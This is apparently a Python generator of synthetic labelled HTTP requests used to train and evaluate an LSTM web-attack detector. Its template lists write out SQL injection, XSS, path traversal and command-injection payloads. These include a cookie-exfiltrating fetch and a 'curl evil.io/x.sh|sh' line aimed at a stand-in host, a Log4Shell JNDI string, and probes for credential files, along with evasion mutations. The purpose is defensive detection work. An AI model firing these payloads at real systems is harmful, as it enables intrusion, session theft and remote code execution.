"""Synthetic labelled request payloads for bootstrapping the LSTM.

Real training should use CSIC 2010 (see ``csic.py``). This generator exists so the
pipeline can be trained and tested end-to-end without downloading anything, and to add
obfuscated attack variants (inline comments, mixed case, URL-encoding) that plain regex
rules tend to miss.

Who calls it: ``train.load_data`` (``--data csic+synth`` or ``synth``). ``evaluate.py`` reuses the SQLI and
XSS templates for its obfuscated set. Attack samples are normal-looking requests with one parameter
replaced by an attack template (or, for some abnormal samples, a probe for a sensitive file).
"""

from __future__ import annotations

import random
from urllib.parse import quote

PATHS = ["/", "/products", "/product", "/search", "/cart", "/checkout", "/login", "/profile",
         "/orders", "/api/items", "/blog/post", "/contact", "/category", "/reviews"]
# Plain page loads without parameters. Without these the model (trained mostly on CSIC's
# site) would treat any page it has never seen, like "/" or "/health", as abnormal.
PAGES = PATHS + ["/health", "/about", "/help", "/faq", "/account", "/account/settings", "/wishlist", "/offers",
                 "/track-order", "/logout", "/register", "/terms", "/privacy", "/careers", "/stores"]
# Static files a browser loads with a page
STATIC = ["/static/css/main.css", "/static/js/app.js", "/static/js/vendor.min.js", "/images/banner.jpg",
          "/images/products/12.png", "/favicon.ico", "/fonts/inter.woff2", "/robots.txt", "/sitemap.xml",
          "/manifest.json", "/assets/logo.svg", "/static/img/hero@2x.webp"]
# First part of REST-style paths such as /products/42
SECTIONS = ["products", "orders", "api/items", "api/v1/products", "blog", "category", "reviews", "users", "deals"]
# Sensitive files that scanners ask for; labelled abnormal
PROBES = ["/.env", "/.git/config", "/wp-config.php.bak", "/backup.sql", "/server-status", "/phpinfo.php",
          "/admin/config.php.old", "/.aws/credentials", "/db.sqlite3", "/WEB-INF/web.xml", "/.htpasswd",
          "/index.php.swp", "/config.yml~", "/.DS_Store", "/cgi-bin/test.cgi"]
# Normal parameter values. "o'brien" teaches the model that a lone quote is not an attack.
WORDS = ["laptop", "phone", "shoes", "red", "cotton", "kurta", "headphones", "book", "watch",
         "bag", "o'brien", "rahul", "priya", "delhi", "mumbai", "gift", "sale", "new arrivals"]
PARAMS = ["id", "q", "page", "sort", "category", "user", "ref", "lang", "size", "color", "item"]

# Attack templates; {v} is replaced by a normal-looking value. Some are already obfuscated.
SQLI = [
    "{v}' or '1'='1", "{v}' or 1=1--", "{v} or 1=1", "{v}' union select null,username,password from users--",
    "{v} union all select 1,2,3", "{v}'; drop table users--", "{v}' and sleep(5)--",
    "{v}' and 1=(select count(*) from information_schema.tables)--", "admin'--", "{v}' order by 3--",
    "{v}) or ('a'='a", "{v}' waitfor delay '0:0:5'--", "{v}' and benchmark(1000000,md5(1))#",
    "{v}' un/**/ion sel/**/ect 1,2--", "{v}'/**/or/**/1=1#", "{v}' || '1'='1",
]
XSS = [
    "<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "<svg/onload=alert('x')>",
    "javascript:alert(document.cookie)", "\"><script>fetch('//evil.io?c='+document.cookie)</script>",
    "<body onload=alert(1)>", "<iframe src=javascript:alert(1)>", "<a href=\"javascript:void(0)\" onmouseover=alert(1)>x</a>",
    "<scr<script>ipt>alert(1)</scr</script>ipt>", "<details open ontoggle=alert(1)>", "'-alert(1)-'",
    "<math><mtext></mtext><mglyph><svg><mtext><style><img src onerror=alert(1)>",
]
ABNORMAL = [
    "../../../../etc/passwd", "..\\..\\windows\\win.ini", "{v};cat /etc/passwd", "{v}|whoami",
    "{v}`id`", "$(curl evil.io/x.sh|sh)", "php://filter/convert.base64-encode/resource=index.php",
    "file:///etc/shadow", "{v}%00.jpg", "${{jndi:ldap://evil.io/a}}", "....//....//etc/passwd",
]


def _value(rng: random.Random) -> str:
    """A harmless parameter value: 40% a number, 40% a word, 20% an e-mail address."""
    choice = rng.random()
    if choice < 0.4:
        return str(rng.randint(1, 99999))
    if choice < 0.8:
        return rng.choice(WORDS)
    return f"{rng.choice(WORDS)}@example.com"


def _mutate(payload: str, rng: random.Random) -> str:
    """Random evasion tricks: case mixing, whitespace swaps, URL-encoding."""
    if rng.random() < 0.45:
        payload = "".join(c.upper() if rng.random() < 0.5 else c for c in payload)
    if rng.random() < 0.3:
        payload = payload.replace(" ", rng.choice(["/**/", "+", "%20", "\t"]))
    if rng.random() < 0.15:
        payload = quote(payload, safe="")  # training text counts as already decoded, so this acts as double encoding
    return payload


def _slug(rng: random.Random) -> str:
    """A word as it appears in a URL path, e.g. "new-arrivals"."""
    return rng.choice(WORDS).replace(" ", "-").replace("'", "")


def _bare(rng: random.Random) -> str:
    """A normal request with no parameters: page, static file, REST-style id or slug path."""
    r = rng.random()
    if r < 0.25:
        return rng.choice(STATIC)
    if r < 0.55:
        return rng.choice(PAGES)
    if r < 0.8:
        tail = str(rng.randint(1, 99999)) if rng.random() < 0.5 else _slug(rng)
        return f"/{rng.choice(SECTIONS)}/{tail}"
    return "/" + "/".join(_slug(rng) for _ in range(rng.randint(1, 3)))


def _request(rng: random.Random, inject: str | None = None) -> str:
    """A request with 1-3 parameters. ``inject`` replaces the value of one of them (the attack)."""
    path = rng.choice(PATHS)
    n = rng.randint(1, 3)
    params = rng.sample(PARAMS, n)
    # Which parameter carries the attack; -1 means none
    target = rng.randrange(n) if inject is not None else -1
    pairs = [f"{p}={inject if i == target else _value(rng)}" for i, p in enumerate(params)]
    query = "&".join(pairs)
    if rng.random() < 0.3:  # sometimes send as a POST body instead of query string
        return f"{path} {query}"
    return f"{path}?{query}"


def generate(n: int = 20000, seed: int = 7) -> list[tuple[str, str]]:
    """Return ``n`` (payload, label) pairs, ~55% normal and the rest split across attacks."""
    rng = random.Random(seed)
    data: list[tuple[str, str]] = []
    for _ in range(n):
        # One random number picks the class: 55% normal, 17% sqli, 16% xss, 12% abnormal
        r = rng.random()
        if r < 0.55:
            data.append((_bare(rng) if rng.random() < 0.4 else _request(rng), "normal"))
            continue
        label, templates = (("sqli", SQLI) if r < 0.72 else ("xss", XSS) if r < 0.88 else ("abnormal", ABNORMAL))
        if label == "abnormal" and rng.random() < 0.35:  # probing for sensitive files
            data.append((rng.choice(PROBES), label))
            continue
        attack = rng.choice(templates).format(v=_value(rng))
        data.append((_request(rng, _mutate(attack, rng)), label))
    return data
